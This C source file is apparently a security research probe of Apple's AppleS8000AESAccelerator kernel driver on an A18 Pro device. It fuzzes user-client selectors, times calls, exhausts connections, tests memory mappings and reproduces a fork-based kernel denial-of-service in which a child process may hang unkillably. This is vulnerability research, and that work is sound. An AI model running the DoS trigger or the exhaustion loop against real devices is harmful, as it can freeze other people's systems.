/*
 * aes_deep_probe.c — IOAESAccelerator Deep Probe for A18 Pro
 *
 * Probes AppleS8000AESAccelerator (IOAESAcceleratorUserClient) to:
 * 1. Characterize selector 2 (the only succeeding selector)
 * 2. Test for the fork-based kernel DoS found on Air M5
 * 3. Probe output data from sel 2
 * 4. Test timing and resource behavior
 *
 * WARNING: The fork test (Phase 4) may create unkillable zombie processes.
 * It uses alarm() timeout to prevent the parent from hanging.
 *
 * Build: clang -o aes_deep_probe aes_deep_probe.c -framework IOKit -framework CoreFoundation
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <signal.h>
#include <sys/wait.h>
#include <sys/time.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>

static const char *err_name(kern_return_t kr) {
    switch (kr) {
        case 0: return "SUCCESS";
        case 0xe00002c1: return "BadArg";
        case 0xe00002c2: return "Error";
        case 0xe00002bc: return "NotPriv";
        case 0xe0000001: return "NotPriv2";
        case 0xe00002d8: return "Unsupported";
        case 0xe00002be: return "NoMem";
        case 0xe00002ed: return "NotReady";
        default: return "Unknown";
    }
}

static uint64_t now_us(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return (uint64_t)tv.tv_sec * 1000000ULL + tv.tv_usec;
}

/* Phase 1: Detailed selector 2 output analysis */
static void probe_sel2_output(io_connect_t conn) {
    printf("\n=== Phase 1: Selector 2 Output Analysis ===\n");

    /* Test with scalar output */
    for (int n_out = 1; n_out <= 8; n_out++) {
        uint64_t s_out[8] = {0xDEADDEADDEADDEADULL};
        uint32_t cnt = n_out;

        kern_return_t kr = IOConnectCallScalarMethod(conn, 2,
            NULL, 0, s_out, &cnt);

        printf("  scalar_out=%d → 0x%08x (%s) actual_out=%u",
            n_out, kr, err_name(kr), cnt);
        if (kr == 0) {
            for (uint32_t i = 0; i < cnt; i++)
                printf(" [%u]=0x%llx", i, s_out[i]);
        }
        printf("\n");
    }

    /* Test with struct output */
    printf("\n  -- Struct output --\n");
    size_t out_sizes[] = {4, 8, 16, 32, 64, 128, 256, 512, 1024, 4096};
    for (int i = 0; i < 10; i++) {
        uint8_t buf[4096];
        memset(buf, 0xAA, sizeof(buf));
        size_t sz = out_sizes[i];

        kern_return_t kr = IOConnectCallStructMethod(conn, 2,
            NULL, 0, buf, &sz);

        printf("  struct_out=%4zu → 0x%08x (%s) actual_sz=%zu",
            out_sizes[i], kr, err_name(kr), sz);

        if (kr == 0 && sz > 0) {
            int nonzero = 0;
            for (size_t j = 0; j < sz; j++)
                if (buf[j] != 0xAA) nonzero++;
            printf(" modified_bytes=%d", nonzero);
            if (nonzero > 0) {
                printf(" DATA:");
                for (size_t j = 0; j < sz && j < 64; j++)
                    printf("%02x", buf[j]);
            }
        }
        printf("\n");
    }

    /* Test with struct input */
    printf("\n  -- Struct input --\n");
    size_t in_sizes[] = {4, 8, 16, 32, 64, 128, 256};
    for (int i = 0; i < 7; i++) {
        uint8_t in_buf[256] = {0};
        uint8_t out_buf[4096] = {0};
        size_t out_sz = sizeof(out_buf);

        kern_return_t kr = IOConnectCallStructMethod(conn, 2,
            in_buf, in_sizes[i], out_buf, &out_sz);

        printf("  struct_in=%3zu → 0x%08x (%s) out_sz=%zu\n",
            in_sizes[i], kr, err_name(kr), out_sz);
    }

    /* Test with scalar input */
    printf("\n  -- Scalar input --\n");
    for (int n_in = 1; n_in <= 4; n_in++) {
        uint64_t s_in[4] = {0};
        uint64_t s_out[4] = {0};
        uint32_t s_out_cnt = 4;

        kern_return_t kr = IOConnectCallScalarMethod(conn, 2,
            s_in, n_in, s_out, &s_out_cnt);

        printf("  scalar_in=%d → 0x%08x (%s) out_cnt=%u\n",
            n_in, kr, err_name(kr), s_out_cnt);
    }
}

/* Phase 2: Timing analysis of sel 2 */
static void probe_sel2_timing(io_connect_t conn) {
    printf("\n=== Phase 2: Selector 2 Timing Analysis ===\n");

    uint64_t times[20];
    for (int i = 0; i < 20; i++) {
        uint64_t t0 = now_us();
        kern_return_t kr = IOConnectCallScalarMethod(conn, 2,
            NULL, 0, NULL, NULL);
        times[i] = now_us() - t0;
    }

    printf("  Timing (us): ");
    uint64_t min = UINT64_MAX, max = 0, sum = 0;
    for (int i = 0; i < 20; i++) {
        printf("%llu ", times[i]);
        if (times[i] < min) min = times[i];
        if (times[i] > max) max = times[i];
        sum += times[i];
    }
    printf("\n  min=%llu max=%llu avg=%llu\n", min, max, sum / 20);

    /* Check if first call is significantly slower (lazy init) */
    if (times[0] > times[1] * 3) {
        printf("  *** LAZY INIT DETECTED: first call %llux slower ***\n",
            times[0] / (times[1] ? times[1] : 1));
    }
}

/* Phase 3: Connection exhaustion test */
static void probe_connection_exhaustion(void) {
    printf("\n=== Phase 3: Connection Exhaustion Test ===\n");

    CFMutableDictionaryRef match = IOServiceMatching("AppleS8000AESAccelerator");
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, match);
    if (!svc) {
        printf("  Service not found\n");
        return;
    }

    io_connect_t conns[1024];
    int count = 0;
    for (int i = 0; i < 1024; i++) {
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conns[i]);
        if (kr != KERN_SUCCESS) {
            printf("  Max connections: %d (failed at %d: 0x%x %s)\n",
                count, i, kr, err_name(kr));
            break;
        }
        count++;
    }

    if (count == 1024) printf("  1024+ connections supported\n");

    /* Test if all connections can use sel 2 */
    int sel2_ok = 0;
    for (int i = 0; i < count && i < 100; i++) {
        kern_return_t kr = IOConnectCallScalarMethod(conns[i], 2,
            NULL, 0, NULL, NULL);
        if (kr == 0) sel2_ok++;
    }
    printf("  sel 2 works on %d/%d connections\n", sel2_ok, count < 100 ? count : 100);

    for (int i = 0; i < count; i++)
        IOServiceClose(conns[i]);
    IOObjectRelease(svc);
}

/* Phase 4: Fork-based DoS test (CAREFUL - may create zombies) */
static volatile int child_alarm = 0;
static void alarm_handler(int sig) { child_alarm = 1; }

static void probe_fork_dos(io_connect_t conn) {
    printf("\n=== Phase 4: Fork-Based DoS Test (from Air M5 finding) ===\n");
    printf("  Testing if sel 2 from forked child creates unkillable zombie...\n");
    printf("  Using 3-second timeout per child\n\n");

    /* Fork a single child, have it call sel 2 with timeout */
    pid_t pid = fork();
    if (pid == 0) {
        /* Child process */
        signal(SIGALRM, alarm_handler);
        alarm(3);

        uint64_t t0 = now_us();
        kern_return_t kr = IOConnectCallScalarMethod(conn, 2,
            NULL, 0, NULL, NULL);
        uint64_t dt = now_us() - t0;

        printf("  CHILD: sel 2 returned 0x%08x (%s) in %lluus\n",
            kr, err_name(kr), dt);
        _exit(0);
    } else if (pid > 0) {
        /* Parent — wait with timeout */
        sleep(1);

        int status;
        pid_t result = waitpid(pid, &status, WNOHANG);

        if (result == 0) {
            printf("  CHILD PID %d: still running after 1s...\n", pid);
            sleep(3);

            result = waitpid(pid, &status, WNOHANG);
            if (result == 0) {
                printf("  *** CHILD PID %d HUNG (unkillable zombie confirmed) ***\n", pid);
                printf("  Sending SIGKILL...\n");
                kill(pid, SIGKILL);
                sleep(1);
                result = waitpid(pid, &status, WNOHANG);
                if (result == 0) {
                    printf("  *** SIGKILL FAILED — uninterruptible kernel state ***\n");
                    printf("  *** KERNEL DoS CONFIRMED ON A18 PRO ***\n");
                } else {
                    printf("  Child killed successfully (not in uninterruptible state)\n");
                }
            } else {
                printf("  Child exited after delay (status=%d)\n", WEXITSTATUS(status));
            }
        } else {
            if (WIFEXITED(status)) {
                printf("  Child exited normally (status=%d) — no hang\n",
                    WEXITSTATUS(status));
            } else if (WIFSIGNALED(status)) {
                printf("  Child killed by signal %d\n", WTERMSIG(status));
            }
        }
    } else {
        perror("  fork failed");
    }
}

/* Phase 5: Memory mapping test */
static void probe_memory_mapping(io_connect_t conn) {
    printf("\n=== Phase 5: Memory Mapping Test ===\n");

    for (uint32_t type = 0; type < 8; type++) {
        mach_vm_address_t addr = 0;
        mach_vm_size_t size = 0;

        kern_return_t kr = IOConnectMapMemory64(conn, type,
            mach_task_self(), &addr, &size, kIOMapAnywhere);

        if (kr == KERN_SUCCESS) {
            printf("  *** type %u: MAPPED at 0x%llx size %llu ***\n",
                type, addr, size);
            IOConnectUnmapMemory64(conn, type, mach_task_self(), addr);
        } else {
            printf("  type %u: 0x%08x (%s)\n", type, kr, err_name(kr));
        }
    }
}

/* Phase 6: Selector 0,1 deeper probe (Error on Neo) */
static void probe_sel01(io_connect_t conn) {
    printf("\n=== Phase 6: Selector 0,1 Deep Probe ===\n");

    for (int sel = 0; sel <= 1; sel++) {
        printf("\n  --- Selector %d ---\n", sel);

        /* Try all scalar counts */
        for (int n = 0; n <= 4; n++) {
            uint64_t s_in[4] = {0};
            kern_return_t kr = IOConnectCallScalarMethod(conn, sel,
                n > 0 ? s_in : NULL, n, NULL, NULL);
            printf("  scalar_in=%d val=0 → 0x%08x (%s)\n", n, kr, err_name(kr));
        }

        /* Try struct sizes */
        for (int sz = 4; sz <= 256; sz *= 2) {
            uint8_t buf[256] = {0};
            kern_return_t kr = IOConnectCallStructMethod(conn, sel,
                buf, sz, NULL, NULL);
            if (kr != 0xe00002c2) {
                printf("  struct_in=%d → 0x%08x (%s) ← DIFFERENT!\n",
                    sz, kr, err_name(kr));
            }
        }
    }
}

int main(int argc, char **argv) {
    int skip_fork = 0;
    if (argc > 1 && strcmp(argv[1], "--no-fork") == 0) {
        skip_fork = 1;
        printf("Skipping fork test (--no-fork)\n");
    }

    printf("=== IOAESAccelerator Deep Probe (A18 Pro) ===\n");
    printf("Target: AppleS8000AESAccelerator → IOAESAcceleratorUserClient\n\n");

    CFMutableDictionaryRef match = IOServiceMatching("AppleS8000AESAccelerator");
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, match);
    if (!svc) {
        printf("ERROR: AppleS8000AESAccelerator not found\n");
        return 1;
    }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    if (kr != KERN_SUCCESS) {
        printf("ERROR: IOServiceOpen failed: 0x%x\n", kr);
        IOObjectRelease(svc);
        return 1;
    }
    printf("Opened connection: 0x%x\n", conn);

    probe_sel2_output(conn);
    probe_sel2_timing(conn);
    probe_sel01(conn);
    probe_connection_exhaustion();
    probe_memory_mapping(conn);

    if (!skip_fork) {
        probe_fork_dos(conn);
    }

    IOServiceClose(conn);
    IOObjectRelease(svc);

    printf("\n=== Probe Complete ===\n");
    return 0;
}
